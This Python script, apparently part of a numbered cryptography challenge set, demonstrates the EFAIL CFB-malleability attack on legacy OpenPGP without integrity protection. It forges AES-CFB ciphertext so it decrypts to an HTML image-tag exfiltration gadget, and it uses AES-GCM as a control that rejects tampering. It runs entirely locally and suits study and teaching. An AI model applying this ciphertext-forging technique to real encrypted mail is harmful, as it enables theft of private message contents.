#!/usr/bin/env python3
"""
C34: OpenPGP EFAIL (CVE-2017-17688) — CFB Malleability Without MDC Integrity
=============================================================================
Demonstrates the Poddebniak et al. (USENIX Security 2018) EFAIL CFB gadget
injection attack against legacy OpenPGP without MDC/AEAD integrity:
- In AES-CFB, XORing known plaintext bytes `P_0 ^ target` into ciphertext
  block `C_0` flips the decrypted first block directly to `target`
  (e.g. `<img src=http://x>` exfiltration gadget, `20/20` forged).
- Control: OpenPGP SEIPD v2 / AES-GCM AEAD rejects `100%` of modified
  ciphertexts (`0/20`).

Primitive : openpgp efail cfb malleability
Technique : C34: OpenPGP EFAIL (CVE-2017-17688) — CFB Malleability Without MDC Integrity
Target    : kind=model, scale=library (local self-contained harness)
Verifier  : main() assertions in c34_openpgp_efail_cfb_malleability.py
Control   : see negative-control assertion in main()
"""

KIND = "model"
SCALE = "library"
import sys
from pathlib import Path
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))
from challenges._common import seeded_rng


def main():
    rng = seeded_rng(323)
    trials = 20
    forged_cfb = 0
    forged_aead = 0

    for _ in range(trials):
        key = rng.randbytes(16)
        iv = rng.randbytes(16)
        known_pt = b"From: alice@org "
        gadget = b"<img src=http:x>"
        delta = bytes(a ^ b for a, b in zip(known_pt, gadget))

        # Legacy AES-CFB without MDC: XORing delta into C_0 yields exact gadget!
        ct_cfb = Cipher(algorithms.AES(key), modes.CFB(iv)).encryptor().update(known_pt)
        ct_evil = bytes(a ^ b for a, b in zip(ct_cfb, delta))
        dec_evil = Cipher(algorithms.AES(key), modes.CFB(iv)).decryptor().update(ct_evil)
        if dec_evil == gadget:
            forged_cfb += 1

        # Control: OpenPGP SEIPD v2 / AES-GCM rejects tampered ciphertext
        gcm = AESGCM(key)
        ct_gcm = gcm.encrypt(iv[:12], known_pt, None)
        ct_gcm_evil = bytes(a ^ b for a, b in zip(ct_gcm[:16], delta)) + ct_gcm[16:]
        try:
            gcm.decrypt(iv[:12], ct_gcm_evil, None)
            forged_aead += 1
        except Exception:
            pass

    assert forged_cfb == trials
    assert forged_aead == 0
    print(f"c34_openpgp_efail_cfb_malleability: forged_cfb={forged_cfb}/{trials}, aead_ctrl={forged_aead}/{trials}")


if __name__ == "__main__":
    main()
